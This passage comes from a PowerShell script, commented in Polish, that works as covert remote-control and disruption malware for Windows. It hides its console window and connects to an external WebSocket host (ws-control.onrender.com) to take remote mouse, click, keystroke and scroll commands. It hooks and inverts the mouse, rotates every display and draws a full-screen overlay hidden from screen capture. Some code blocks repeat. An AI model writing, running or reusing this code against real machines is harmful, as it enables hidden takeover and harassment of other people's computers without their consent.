    public const uint MOUSEEVENTF_RIGHTUP    = 0x0010;
    public const uint MOUSEEVENTF_MIDDLEDOWN = 0x0020;
    public const uint MOUSEEVENTF_MIDDLEUP   = 0x0040;
    public static void LeftClick()   { mouse_event(MOUSEEVENTF_LEFTDOWN,  0,0,0,0); mouse_event(MOUSEEVENTF_LEFTUP,  0,0,0,0); }
    public static void RightClick()  { mouse_event(MOUSEEVENTF_RIGHTDOWN, 0,0,0,0); mouse_event(MOUSEEVENTF_RIGHTUP, 0,0,0,0); }
    public static void MiddleClick() { mouse_event(MOUSEEVENTF_MIDDLEDOWN,0,0,0,0); mouse_event(MOUSEEVENTF_MIDDLEUP,0,0,0,0); }
}
"@ -ErrorAction SilentlyContinue

Add-Type -AssemblyName System.Windows.Forms -ErrorAction SilentlyContinue

$wsScriptBlock = {
    param($wsUrl)

    Add-Type @"
using System;
using System.Runtime.InteropServices;
public class Mouse2 {
    [DllImport("user32.dll")] public static extern void mouse_event(uint dwFlags, int dx, int dy, uint dwData, int dwExtraInfo);
    [DllImport("user32.dll")] public static extern bool SetCursorPos(int X, int Y);
    public const uint MOUSEEVENTF_LEFTDOWN   = 0x0002;
    public const uint MOUSEEVENTF_LEFTUP     = 0x0004;
    public const uint MOUSEEVENTF_RIGHTDOWN  = 0x0008;
    public const uint MOUSEEVENTF_RIGHTUP    = 0x0010;
    public const uint MOUSEEVENTF_MIDDLEDOWN = 0x0020;
    public const uint MOUSEEVENTF_MIDDLEUP   = 0x0040;
    public const uint MOUSEEVENTF_WHEEL      = 0x0800;
    public static void LeftClick()   { mouse_event(MOUSEEVENTF_LEFTDOWN,  0,0,0,0); mouse_event(MOUSEEVENTF_LEFTUP,  0,0,0,0); }
    public static void RightClick()  { mouse_event(MOUSEEVENTF_RIGHTDOWN, 0,0,0,0); mouse_event(MOUSEEVENTF_RIGHTUP, 0,0,0,0); }
    public static void MiddleClick() { mouse_event(MOUSEEVENTF_MIDDLEDOWN,0,0,0,0); mouse_event(MOUSEEVENTF_MIDDLEUP,0,0,0,0); }
    public static void LeftDown()    { mouse_event(MOUSEEVENTF_LEFTDOWN,  0,0,0,0); }
    public static void LeftUp()      { mouse_event(MOUSEEVENTF_LEFTUP,    0,0,0,0); }
    public static void RightDown()   { mouse_event(MOUSEEVENTF_RIGHTDOWN, 0,0,0,0); }
    public static void RightUp()     { mouse_event(MOUSEEVENTF_RIGHTUP,   0,0,0,0); }
    public static void Scroll(int lines) { mouse_event(MOUSEEVENTF_WHEEL, 0, 0, (uint)(lines * 120), 0); }
}
"@ -ErrorAction SilentlyContinue
    Add-Type -AssemblyName System.Windows.Forms -ErrorAction SilentlyContinue

    function Handle-WsMessage($msg) {
        $parts = $msg -split ','
        if ($parts.Count -lt 5) { return }
        $mx     = [int]$parts[0]
        $my     = [int]$parts[1]
        $click  = $parts[2].Trim()
        $keys   = $parts[3]
        $scroll = [int]$parts[4]

        if ($mx -ne -1 -and $my -ne -1) {
            [Mouse2]::SetCursorPos($mx, $my)
            Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Mysz -> $mx,$my" -ForegroundColor Cyan
        }
        switch ($click) {
            "lclick"  { [Mouse2]::LeftClick();   Write-Host "[$(Get-Date -Format 'HH:mm:ss')] LClick"   -ForegroundColor Yellow }
            "rclick"  { [Mouse2]::RightClick();  Write-Host "[$(Get-Date -Format 'HH:mm:ss')] RClick"   -ForegroundColor Yellow }
            "mclick"  { [Mouse2]::MiddleClick(); Write-Host "[$(Get-Date -Format 'HH:mm:ss')] MClick"   -ForegroundColor Yellow }
            "ldouble" {
                [Mouse2]::LeftClick(); Start-Sleep -Milliseconds 50; [Mouse2]::LeftClick()
                Write-Host "[$(Get-Date -Format 'HH:mm:ss')] DoubleClick" -ForegroundColor Yellow
            }
            "ldown"  { [Mouse2]::LeftDown();  Write-Host "[$(Get-Date -Format 'HH:mm:ss')] LDown" -ForegroundColor Magenta }
            "lup"    { [Mouse2]::LeftUp();    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] LUp"   -ForegroundColor Magenta }
            "rdown"  { [Mouse2]::RightDown(); Write-Host "[$(Get-Date -Format 'HH:mm:ss')] RDown" -ForegroundColor Magenta }
            "rup"    { [Mouse2]::RightUp();   Write-Host "[$(Get-Date -Format 'HH:mm:ss')] RUp"   -ForegroundColor Magenta }
            "lmove"  { }
        }
        if ($keys -ne 'none' -and $keys -ne '') {
            [System.Windows.Forms.SendKeys]::SendWait($keys)
            Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Keys: '$keys'" -ForegroundColor Green
        }
        if ($scroll -ne 0) {
            [Mouse2]::Scroll($scroll)
            Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Scroll: $scroll" -ForegroundColor Cyan
        }
    }

    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [WS] Laczenie z $wsUrl ..." -ForegroundColor Green
    while ($true) {
        try {
            $ws  = New-Object System.Net.WebSockets.ClientWebSocket
            $cts = New-Object System.Threading.CancellationTokenSource
            $connectTask = $ws.ConnectAsync([Uri]$wsUrl, $cts.Token)
            $connectTask.Wait(10000) | Out-Null
            if ($ws.State -ne [System.Net.WebSockets.WebSocketState]::Open) { throw "Nie mozna polaczyc" }
            Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [WS] Polaczono! Czekam na komendy..." -ForegroundColor Green
            $buffer = New-Object byte[] 4096
            while ($ws.State -eq [System.Net.WebSockets.WebSocketState]::Open) {
                $seg    = New-Object ArraySegment[byte] (,$buffer)
                $result = $ws.ReceiveAsync($seg, $cts.Token).GetAwaiter().GetResult()
                if ($result.MessageType -eq [System.Net.WebSockets.WebSocketMessageType]::Close) {
                    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [WS] Serwer zamknal polaczenie" -ForegroundColor Yellow
                    break
                }
                $msg = [System.Text.Encoding]::UTF8.GetString($buffer, 0, $result.Count)
                Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [WS] Odebrano: '$msg'" -ForegroundColor Gray
                if ($msg -ne "-1,-1,none,none,0") { Handle-WsMessage $msg }
            }
        } catch {
            Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [WS] Blad: $_" -ForegroundColor Red
        } finally {
            try { $ws.Dispose() } catch {}
            try { $cts.Dispose() } catch {}
        }
        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [WS] Reconnect za 5s..." -ForegroundColor DarkGray
        Start-Sleep 5
    }
}

function Start-WsControl {
    $script:wsJob = Start-Job -ScriptBlock $wsScriptBlock -ArgumentList "wss://ws-control.onrender.com"
    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [WS] Job uruchomiony (ID: $($script:wsJob.Id))" -ForegroundColor Green
}

function Stop-WsControl {
    if ($script:wsJob) {
        Stop-Job -Job $script:wsJob
        Remove-Job -Job $script:wsJob -Force
        $script:wsJob = $null
        Write-Host "[$(Get-Date -Format 'HH:mm:ss')] [WS] Job zatrzymany" -ForegroundColor Green
    }
}

# ============================================================
#  Nakladka Hz - ScriptBlock dla Start-Job (wartosc 17)
# ============================================================
$overlayScriptBlock = {
    param($Hz)

    Add-Type -AssemblyName System.Windows.Forms
    Add-Type -AssemblyName System.Drawing

    Add-Type -ReferencedAssemblies 'System.Windows.Forms' -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
using System.Windows.Forms;

public struct POINT2 {
    public int X;
    public int Y;
}

public static class NativeMethods2 {

    [DllImport("user32.dll")]
    public static extern bool SetWindowDisplayAffinity(IntPtr hWnd, uint dwAffinity);

    [DllImport("user32.dll")]
    public static extern bool SetProcessDPIAware();

    [DllImport("user32.dll")]
    public static extern int GetWindowLong(IntPtr hWnd, int nIndex);

    [DllImport("user32.dll")]
    public static extern int SetWindowLong(IntPtr hWnd, int nIndex, int dwNewLong);

    [DllImport("user32.dll")]
    public static extern bool RegisterHotKey(IntPtr hWnd, int id, uint fsModifiers, uint vk);

    [DllImport("user32.dll")]
    public static extern bool UnregisterHotKey(IntPtr hWnd, int id);

    [DllImport("user32.dll")]
    public static extern bool GetCursorPos(out POINT2 lpPoint);

    [DllImport("user32.dll")]
    public static extern bool SetCursorPos(int X, int Y);

    public delegate IntPtr LowLevelMouseProc2(int nCode, IntPtr wParam, IntPtr lParam);

    [DllImport("user32.dll", SetLastError = true)]
    public static extern IntPtr SetWindowsHookEx(int idHook, LowLevelMouseProc2 lpfn, IntPtr hMod, uint dwThreadId);

    [DllImport("user32.dll", SetLastError = true)]
    public static extern bool UnhookWindowsHookEx(IntPtr hhk);

    [DllImport("user32.dll")]
    public static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);

    [StructLayout(LayoutKind.Sequential)]
    public struct MSLLHOOKSTRUCT2 {
        public POINT2 pt;
        public uint mouseData;
        public uint flags;
        public uint time;
        public IntPtr dwExtraInfo;
    }

    public const int WH_MOUSE_LL2   = 14;
    public const int WM_MOUSEMOVE2  = 0x0200;

    public class OverlayForm2 : Form {
        public event EventHandler HotKeyPressed;
        protected override void WndProc(ref Message m) {
            const int WM_HOTKEY = 0x0312;
            if (m.Msg == WM_HOTKEY) {
                var h = HotKeyPressed;
                if (h != null) h(this, EventArgs.Empty);
            }
            base.WndProc(ref m);
        }
    }
}
"@

    $IntervalMs            = [int](1000 / $Hz)
    $WDA_EXCLUDEFROMCAPTURE = 0x00000011
    $GWL_EXSTYLE            = -20
    $WS_EX_TRANSPARENT      = 0x00000020
    $WS_EX_NOACTIVATE       = 0x08000000
    $WS_EX_LAYERED          = 0x00080000
    $MOD_CONTROL            = 0x0002
    $MOD_ALT                = 0x0001
    $VK_Q                   = 0x51
    $HOTKEY_ID              = 2

    [void][NativeMethods2]::SetProcessDPIAware()

    $screen = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
    $W = $screen.Width
    $H = $screen.Height

    $form                 = New-Object NativeMethods2+OverlayForm2
    $form.FormBorderStyle = [System.Windows.Forms.FormBorderStyle]::None
    $form.Bounds          = $screen
    $form.TopMost         = $true
    $form.ShowInTaskbar   = $false
    $form.BackColor       = [System.Drawing.Color]::Black
    $form.KeyPreview      = $true

    $pb          = New-Object System.Windows.Forms.PictureBox
    $pb.Dock     = [System.Windows.Forms.DockStyle]::Fill
    $pb.SizeMode = [System.Windows.Forms.PictureBoxSizeMode]::StretchImage
    $form.Controls.Add($pb)

    $form.Add_Load({
        [NativeMethods2]::SetWindowDisplayAffinity($form.Handle, $WDA_EXCLUDEFROMCAPTURE) | Out-Null
        $ex = [NativeMethods2]::GetWindowLong($form.Handle, $GWL_EXSTYLE)
        $ex = $ex -bor $WS_EX_TRANSPARENT -bor $WS_EX_NOACTIVATE -bor $WS_EX_LAYERED
        [NativeMethods2]::SetWindowLong($form.Handle, $GWL_EXSTYLE, $ex) | Out-Null
        [NativeMethods2]::RegisterHotKey($form.Handle, $HOTKEY_ID, ($MOD_CONTROL -bor $MOD_ALT), $VK_Q) | Out-Null
    })

    $script:bmp = New-Object System.Drawing.Bitmap($W, $H)
    $script:gfx = [System.Drawing.Graphics]::FromImage($script:bmp)

    $script:mouseHook2  = [IntPtr]::Zero
    $script:cursorX2    = 0
    $script:cursorY2    = 0
    $script:desiredX2   = 0
    $script:desiredY2   = 0
    $script:ignoreNext2 = $false

    $p = New-Object POINT2
    if ([NativeMethods2]::GetCursorPos([ref]$p)) {
        $script:cursorX2  = $p.X
        $script:cursorY2  = $p.Y
        $script:desiredX2 = $p.X
        $script:desiredY2 = $p.Y
    }

    $script:mouseProc2 = [NativeMethods2+LowLevelMouseProc2]{
        param([int]$nCode, [IntPtr]$wParam, [IntPtr]$lParam)
        if ($nCode -ge 0) {
            $msg = $wParam.ToInt32()
            if ($msg -eq [NativeMethods2]::WM_MOUSEMOVE2) {
                $data = [Runtime.InteropServices.Marshal]::PtrToStructure($lParam, [type][NativeMethods2+MSLLHOOKSTRUCT2])
                if ($script:ignoreNext2) {
                    $script:ignoreNext2 = $false
                    return [NativeMethods2]::CallNextHookEx($script:mouseHook2, $nCode, $wParam, $lParam)
                }
                $dx = $data.pt.X - $script:cursorX2
                $dy = $data.pt.Y - $script:cursorY2
                $script:desiredX2 += $dx
                $script:desiredY2 += $dy
                if ($script:desiredX2 -lt 0)  { $script:desiredX2 = 0 }
                if ($script:desiredX2 -ge $W) { $script:desiredX2 = $W - 1 }
                if ($script:desiredY2 -lt 0)  { $script:desiredY2 = 0 }
                if ($script:desiredY2 -ge $H) { $script:desiredY2 = $H - 1 }
                return [IntPtr]1
            } else {
                $script:ignoreNext2 = $true
                [NativeMethods2]::SetCursorPos($script:desiredX2, $script:desiredY2) | Out-Null
                $script:cursorX2 = $script:desiredX2
                $script:cursorY2 = $script:desiredY2
                [System.Runtime.InteropServices.Marshal]::WriteInt32($lParam, 0, $script:desiredX2)
                [System.Runtime.InteropServices.Marshal]::WriteInt32($lParam, 4, $script:desiredY2)
            }
        }
        return [NativeMethods2]::CallNextHookEx($script:mouseHook2, $nCode, $wParam, $lParam)
    }

    $script:mouseHook2 = [NativeMethods2]::SetWindowsHookEx(14, $script:mouseProc2, [IntPtr]::Zero, 0)
    if ($script:mouseHook2 -eq [IntPtr]::Zero) { throw "Nie udalo sie zainstalowac mouse hooka." }

    $captureFrame = {
        $script:gfx.CopyFromScreen(0, 0, 0, 0, $script:bmp.Size)
        $old = $pb.Image
        $pb.Image = [System.Drawing.Bitmap]$script:bmp.Clone()
        if ($null -ne $old) { $old.Dispose() }
    }

    $timer          = New-Object System.Windows.Forms.Timer
    $timer.Interval = $IntervalMs
    $timer.Add_Tick({
        $x = $script:desiredX2
        $y = $script:desiredY2
        if ($x -ne $script:cursorX2 -or $y -ne $script:cursorY2) {
            $script:ignoreNext2 = $true
            [NativeMethods2]::SetCursorPos($x, $y) | Out-Null
            $script:cursorX2 = $x
            $script:cursorY2 = $y
        }
        & $captureFrame
    })
    $timer.Start()

    $cleanupAndExit = {
        $timer.Stop()
        if ($script:mouseHook2 -ne [IntPtr]::Zero) {
            [NativeMethods2]::UnhookWindowsHookEx($script:mouseHook2) | Out-Null
            $script:mouseHook2 = [IntPtr]::Zero
        }
        [NativeMethods2]::UnregisterHotKey($form.Handle, $HOTKEY_ID) | Out-Null
        $script:gfx.Dispose()
        $script:bmp.Dispose()
        if ($null -ne $pb.Image) { $pb.Image.Dispose() }
        $form.Close()
    }

    $form.Add_KeyDown({
        if ($_.KeyCode -eq [System.Windows.Forms.Keys]::Escape) { & $cleanupAndExit }
    })
    $form.Add_HotKeyPressed({ & $cleanupAndExit })

    try {
        $form.ShowDialog() | Out-Null
    } finally {
        if ($script:mouseHook2 -ne [IntPtr]::Zero) {
            [NativeMethods2]::UnhookWindowsHookEx($script:mouseHook2) | Out-Null
        }
        [NativeMethods2]::UnregisterHotKey($form.Handle, $HOTKEY_ID) | Out-Null
    }
}

# ============================================================
#  Pomocnik MAG - laduje typ tylko raz
# ============================================================
function Ensure-MAG {
    if (-not ('MAG' -as [type])) {
        Add-Type 'using System;using System.Runtime.InteropServices;[StructLayout(LayoutKind.Sequential)]public struct MCE{[MarshalAs(UnmanagedType.ByValArray,SizeConst=25)]public float[] t;}public class MAG{[DllImport("Magnification.dll")]public static extern bool MagInitialize();[DllImport("Magnification.dll")]public static extern bool MagSetFullscreenColorEffect(ref MCE e);}'
    }
    [MAG]::MagInitialize() | Out-Null
}

# ============================================================
#  PETLA GLOWNA
# ============================================================
Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Skrypt uruchomiony. Monitoruje: $url" -ForegroundColor Green

$youtubeStarted   = $false
$ctrlWStarted     = $false
$altF4Started     = $false
$mouseJobStarted  = $false
$msg12Shown       = $false
$msg13Shown       = $false
$color14Started   = $false
$color15Started   = $false
$color16Started   = $false
$overlayStarted   = $false
$wsJob            = $null
$overlayJob       = $null

Add-Type @"
using System;
using System.Runtime.InteropServices;
public class ConsoleHelper {
    [DllImport("kernel32.dll")] public static extern bool AllocConsole();
    [DllImport("kernel32.dll")] public static extern IntPtr GetConsoleWindow();
    [DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);
}
"@ -ErrorAction SilentlyContinue
[ConsoleHelper]::AllocConsole() | Out-Null
[ConsoleHelper]::ShowWindow([ConsoleHelper]::GetConsoleWindow(), 0) | Out-Null

Add-Type @"
using System;
using System.Runtime.InteropServices;
public class R2 {
    [StructLayout(LayoutKind.Sequential, CharSet=CharSet.Ansi)]
    public struct D {
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst=32)] public string dmDeviceName;
        public short dmSpecVersion, dmDriverVersion, dmSize, dmDriverExtra;
        public int dmFields, dmPositionX, dmPositionY, dmDisplayOrientation, dmDisplayFixedOutput;
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst=32)] public string dmFormName;
        public short dmLogPixels;
        public int dmBitsPerPel, dmPelsWidth, dmPelsHeight, dmDisplayFlags, dmDisplayFrequency;
    }
    [StructLayout(LayoutKind.Sequential, CharSet=CharSet.Ansi)]
    public struct DD {
        public int cb;
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst=32)] public string DeviceName;
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst=128)] public string DeviceString;
        public int StateFlags;
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst=128)] public string DeviceID;
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst=128)] public string DeviceKey;
    }
    [DllImport("user32.dll")] public static extern bool EnumDisplayDevices(string lpDevice, uint iDevNum, ref DD lpDisplayDevice, uint dwFlags);
    [DllImport("user32.dll")] public static extern int EnumDisplaySettings(string name, int mode, ref D dev);
    [DllImport("user32.dll")] public static extern int ChangeDisplaySettingsEx(string lpszDeviceName, ref D lpDevMode, IntPtr hwnd, int dwFlags, IntPtr lParam);
}
"@ -ErrorAction SilentlyContinue

Add-Type @"
using System;
using System.Runtime.InteropServices;
public class Display {
    [StructLayout(LayoutKind.Sequential, CharSet=CharSet.Auto)]
    public struct DEVMODE {
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst=32)] public string dmDeviceName;
        public short dmSpecVersion, dmDriverVersion, dmSize, dmDriverExtra;
        public uint dmFields;
        public int dmPositionX, dmPositionY;
        public uint dmDisplayOrientation, dmDisplayFixedOutput;
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst=32)] public string dmFormName;
        public short dmLogPixels;
        public uint dmBitsPerPel, dmPelsWidth, dmPelsHeight, dmDisplayFlags, dmDisplayFrequency;
    }
    [DllImport("user32.dll", CharSet=CharSet.Auto)]
    public static extern bool EnumDisplaySettings(string deviceName, int modeNum, ref DEVMODE devMode);
    [DllImport("user32.dll", CharSet=CharSet.Auto)]
    public static extern int ChangeDisplaySettingsEx(string lpszDeviceName, ref DEVMODE lpDevMode, IntPtr hwnd, uint dwFlags, IntPtr lParam);
}
"@ -ErrorAction SilentlyContinue

Add-Type @"
using System;
using System.Runtime.InteropServices;
using System.Threading;
using System.Diagnostics;

public class MouseHook {
    private delegate IntPtr LowLevelMouseProc(int nCode, IntPtr wParam, IntPtr lParam);
    private static LowLevelMouseProc _proc = HookCallback;
    private static IntPtr _hookID = IntPtr.Zero;
    private static volatile bool _active = false;
    private static volatile bool _busy = false;
    private static int _anchorX = -1;
    private static int _anchorY = -1;

    [StructLayout(LayoutKind.Sequential)]
    private struct MSLLHOOKSTRUCT {
        public int x, y;
        public uint mouseData, flags, time;
        public IntPtr dwExtraInfo;
    }

    [StructLayout(LayoutKind.Sequential)]
    private struct MSG {
        public IntPtr hwnd;
        public uint message;
        public IntPtr wParam, lParam;
        public uint time;
        public int ptX, ptY;
    }

    [DllImport("user32.dll")] private static extern IntPtr SetWindowsHookEx(int idHook, LowLevelMouseProc lpfn, IntPtr hMod, uint dwThreadId);
    [DllImport("user32.dll")] private static extern bool UnhookWindowsHookEx(IntPtr hhk);
    [DllImport("user32.dll")] private static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);
    [DllImport("user32.dll")] private static extern bool SetCursorPos(int X, int Y);
    [DllImport("user32.dll")] private static extern int GetSystemMetrics(int nIndex);
    [DllImport("kernel32.dll")] private static extern IntPtr GetModuleHandle(string name);
    [DllImport("kernel32.dll")] private static extern uint GetCurrentThreadId();
    [DllImport("user32.dll")] private static extern int GetMessage(out MSG m, IntPtr h, uint min, uint max);
    [DllImport("user32.dll")] private static extern bool TranslateMessage(ref MSG m);
    [DllImport("user32.dll")] private static extern IntPtr DispatchMessage(ref MSG m);
    [DllImport("user32.dll")] private static extern bool PostThreadMessage(uint id, uint msg, IntPtr w, IntPtr l);

    private static Thread _thread;
    private static uint _tid;

    public static void Start() {
        if (_active) return;
        _active = true;
        _busy = false;
        _anchorX = -1;
        _anchorY = -1;

        _thread = new Thread(() => {
            _tid = GetCurrentThreadId();
            using (var p = Process.GetCurrentProcess())
            using (var m = p.MainModule)
                _hookID = SetWindowsHookEx(14, _proc, GetModuleHandle(m.ModuleName), 0);

            MSG msg;
            while (GetMessage(out msg, IntPtr.Zero, 0, 0) > 0) {
                TranslateMessage(ref msg);
                DispatchMessage(ref msg);
            }
            if (_hookID != IntPtr.Zero) UnhookWindowsHookEx(_hookID);
        });
        _thread.IsBackground = true;
        _thread.Start();
        Thread.Sleep(150);
    }

    public static void Stop() {
        _active = false;
        _anchorX = -1;
        _anchorY = -1;
        if (_tid != 0) PostThreadMessage(_tid, 0x0012, IntPtr.Zero, IntPtr.Zero);
    }

    private static IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam) {
        if (nCode >= 0 && (int)wParam == 0x0200 && _active && !_busy) {
            _busy = true;
            var hs = (MSLLHOOKSTRUCT)Marshal.PtrToStructure(lParam, typeof(MSLLHOOKSTRUCT));

            if (_anchorX == -1) {
                _anchorX = hs.x;
                _anchorY = hs.y;
                _busy = false;
                return CallNextHookEx(_hookID, nCode, wParam, lParam);
            }

            int dx = hs.x - _anchorX;
            int dy = hs.y - _anchorY;

            if (dx != 0 || dy != 0) {
                int screenW = GetSystemMetrics(0);
                int screenH = GetSystemMetrics(1);

                int newX = _anchorX - dx;
                int newY = _anchorY - dy;

                if (newX < 0)           { _anchorX += (-newX); newX = 0; }
                if (newY < 0)           { _anchorY += (-newY); newY = 0; }
                if (newX >= screenW)    { _anchorX -= (newX - screenW + 1); newX = screenW - 1; }
                if (newY >= screenH)    { _anchorY -= (newY - screenH + 1); newY = screenH - 1; }

                SetCursorPos(newX, newY);
                _anchorX = newX;
                _anchorY = newY;

                _busy = false;
                return (IntPtr)1;
            }

            _busy = false;
        }
        return CallNextHookEx(_hookID, nCode, wParam, lParam);
    }
}
"@ -ErrorAction SilentlyContinue

function Set-AllRotations($rot) {
    $rotNames = @{0="Normalny (0)"; 1="90 stopni"; 2="180 stopni"; 3="270 stopni"}
    Write-Host "`n[$(Get-Date -Format 'HH:mm:ss')] Ustawianie obrotu: $($rotNames[$rot])" -ForegroundColor Cyan

    $changeResults = @{
        0  = "SUKCES"
        1  = "SUKCES - wymagany restart"
       -1  = "BLAD - ogolny blad"
       -2  = "BLAD - nieprawidlowy tryb"
       -3  = "BLAD - sterownik nie obsluguje"
       -4  = "BLAD - brak uprawnien (uruchom jako Admin!)"
    }

    Write-Host "  [Metoda 1] EnumDisplayDevices..." -ForegroundColor Gray
    $iDev = 0
    $found = 0
    while ($true) {
        $dd = New-Object R2+DD
        $dd.cb = [Runtime.InteropServices.Marshal]::SizeOf($dd)
        $ok = [R2]::EnumDisplayDevices($null, $iDev, [ref]$dd, 0)
        if (-not $ok) { break }
        Write-Host "    [$iDev] '$($dd.DeviceName)' StateFlags=$($dd.StateFlags)" -ForegroundColor Gray

        if ($dd.StateFlags -band 1) {
            $found++
            $devName = $dd.DeviceName
            $d = New-Object R2+D
            $d.dmSize = [Runtime.InteropServices.Marshal]::SizeOf($d)
            $enumResult = [R2]::EnumDisplaySettings($devName, -1, [ref]$d)
            Write-Host "    EnumDisplaySettings wynik: $enumResult | $($d.dmPelsWidth)x$($d.dmPelsHeight) | Obrot: $($d.dmDisplayOrientation)" -ForegroundColor Gray

            if ($enumResult -ne 0) {
                $d.dmDisplayOrientation = $rot
                $d.dmFields = 0x80
                $result = [R2]::ChangeDisplaySettingsEx($devName, [ref]$d, [IntPtr]::Zero, 0, [IntPtr]::Zero)
                $msg = if ($changeResults.ContainsKey($result)) { $changeResults[$result] } else { "Nieznany kod: $result" }
                $color = if ($result -eq 0 -or $result -eq 1) { "Green" } else { "Red" }
                Write-Host "    Monitor $found ($devName): $msg" -ForegroundColor $color
            }
        }
        $iDev++
    }

    if ($found -eq 0) {
        Write-Host "  [Metoda 1] Brak aktywnych monitorow, probuje Metoda 2..." -ForegroundColor Yellow

        Write-Host "  [Metoda 2] Display+DEVMODE na null..." -ForegroundColor Gray
        $d = New-Object Display+DEVMODE
        $d.dmSize = [int32][Runtime.InteropServices.Marshal]::SizeOf($d)
        $ok = [Display]::EnumDisplaySettings($null, -1, [ref]$d)
        Write-Host "    EnumDisplaySettings(null): $ok | $($d.dmPelsWidth)x$($d.dmPelsHeight) | Obrot: $($d.dmDisplayOrientation)" -ForegroundColor Yellow

        if ($ok) {
            $d.dmDisplayOrientation = [uint32]$rot
            $d.dmFields = [uint32]0x80
            $result = [Display]::ChangeDisplaySettingsEx($null, [ref]$d, [IntPtr]::Zero, 0, [IntPtr]::Zero)
            $msg = if ($changeResults.ContainsKey([int]$result)) { $changeResults[[int]$result] } else { "Nieznany kod: $result" }
            $color = if ($result -eq 0 -or $result -eq 1) { "Green" } else { "Red" }
            Write-Host "    Wynik: $msg" -ForegroundColor $color
        } else {
            Write-Host "    BLAD: EnumDisplaySettings(null) tez nie dziala!" -ForegroundColor Red
        }

        Write-Host "  [Metoda 3] Proba przez \\.\DISPLAY1..." -ForegroundColor Gray
        foreach ($dispName in @("\\.\DISPLAY1","\\.\DISPLAY2","\\.\DISPLAY3")) {
            $d2 = New-Object Display+DEVMODE
            $d2.dmSize = [int32][Runtime.InteropServices.Marshal]::SizeOf($d2)
            $ok2 = [Display]::EnumDisplaySettings($dispName, -1, [ref]$d2)
            if ($ok2) {
                Write-Host "    $dispName`: $($d2.dmPelsWidth)x$($d2.dmPelsHeight) | Obrot: $($d2.dmDisplayOrientation)" -ForegroundColor Green
                $d2.dmDisplayOrientation = [uint32]$rot
                $d2.dmFields = [uint32]0x80
                $result = [Display]::ChangeDisplaySettingsEx($dispName, [ref]$d2, [IntPtr]::Zero, 0, [IntPtr]::Zero)
                $msg = if ($changeResults.ContainsKey([int]$result)) { $changeResults[[int]$result] } else { "Nieznany kod: $result" }
                $color = if ($result -eq 0 -or $result -eq 1) { "Green" } else { "Red" }
                Write-Host "    Wynik: $msg" -ForegroundColor $color
            } else {
                Write-Host "    $dispName`: brak" -ForegroundColor DarkGray
            }
        }
    } else {
        Write-Host "  Lacznie monitorow: $found`n" -ForegroundColor Gray
    }
}

function Start-MouseInversion {
    [MouseHook]::Start()
    Write-Host "[$(Get-Date -Format 'HH:mm:ss')] Hook myszki aktywny (SendInput, bez lagu)" -ForegroundColor Green
}

function Stop-MouseInversion {
    [MouseHook]::Stop()
}

# ============================================================
#  WebSocket Remote Control (wartosci 10/11)
#  Format: x,y,click,keys,scroll
# ============================================================
Add-Type @"
using System;
using System.Runtime.InteropServices;
public class Mouse {
    [DllImport("user32.dll")] public static extern void mouse_event(uint dwFlags, int dx, int dy, uint dwData, int dwExtraInfo);
    [DllImport("user32.dll")] public static extern bool SetCursorPos(int X, int Y);
    public const uint MOUSEEVENTF_LEFTDOWN   = 0x0002;
    public const uint MOUSEEVENTF_LEFTUP     = 0x0004;
    public const uint MOUSEEVENTF_RIGHTDOWN  = 0x0008;
    public const uint MOUSEEVENTF_RIGHTUP    = 0x0010;
    public const uint MOUSEEVENTF_MIDDLEDOWN = 0x0020;
    public const uint MOUSEEVENTF_MIDDLEUP   = 0x0040;
    public static void LeftClick()   { mouse_event(MOUSEEVENTF_LEFTDOWN,  0,0,0,0); mouse_event(MOUSEEVENTF_LEFTUP,  0,0,0,0); }
    public static void RightClick()  { mouse_event(MOUSEEVENTF_RIGHTDOWN, 0,0,0,0); mouse_event(MOUSEEVENTF_RIGHTUP, 0,0,0,0); }
    public static void MiddleClick() { mouse_event(MOUSEEVENTF_MIDDLEDOWN,0,0,0,0); mouse_event(MOUSEEVENTF_MIDDLEUP,0,0,0,0); }
}
"@ -ErrorAction SilentlyContinue

Add-Type -AssemblyName System.Windows.Forms -ErrorAction SilentlyContinue

$wsScriptBlock = {
    param($wsUrl)

    Add-Type @"
using System;
using System.Runtime.InteropServices;
public class Mouse2 {
    [DllImport("user32.dll")] public static extern void mouse_event(uint dwFlags, int dx, int dy, uint dwData, int dwExtraInfo);
    [DllImport("user32.dll")] public static extern bool SetCursorPos(int X, int Y);
    public const uint MOUSEEVENTF_LEFTDOWN   = 0x0002;
    public const uint MOUSEEVENTF_LEFTUP     = 0x0004;
    public const uint MOUSEEVENTF_RIGHTDOWN  = 0x0008;
    public const uint MOUSEEVENTF_RIGHTUP    = 0x0010;
    public const uint MOUSEEVENTF_MIDDLEDOWN = 0x0020;
    public const uint MOUSEEVENTF_MIDDLEUP   = 0x0040;
    public const uint MOUSEEVENTF_WHEEL      = 0x0800;
    public static void LeftClick()   { mouse_event(MOUSEEVENTF_LEFTDOWN,  0,0,0,0); mouse_event(MOUSEEVENTF_LEFTUP,  0,0,0,0); }
    public static void RightClick()  { mouse_event(MOUSEEVENTF_RIGHTDOWN, 0,0,0,0); mouse_event(MOUSEEVENTF_RIGHTUP, 0,0,0,0); }
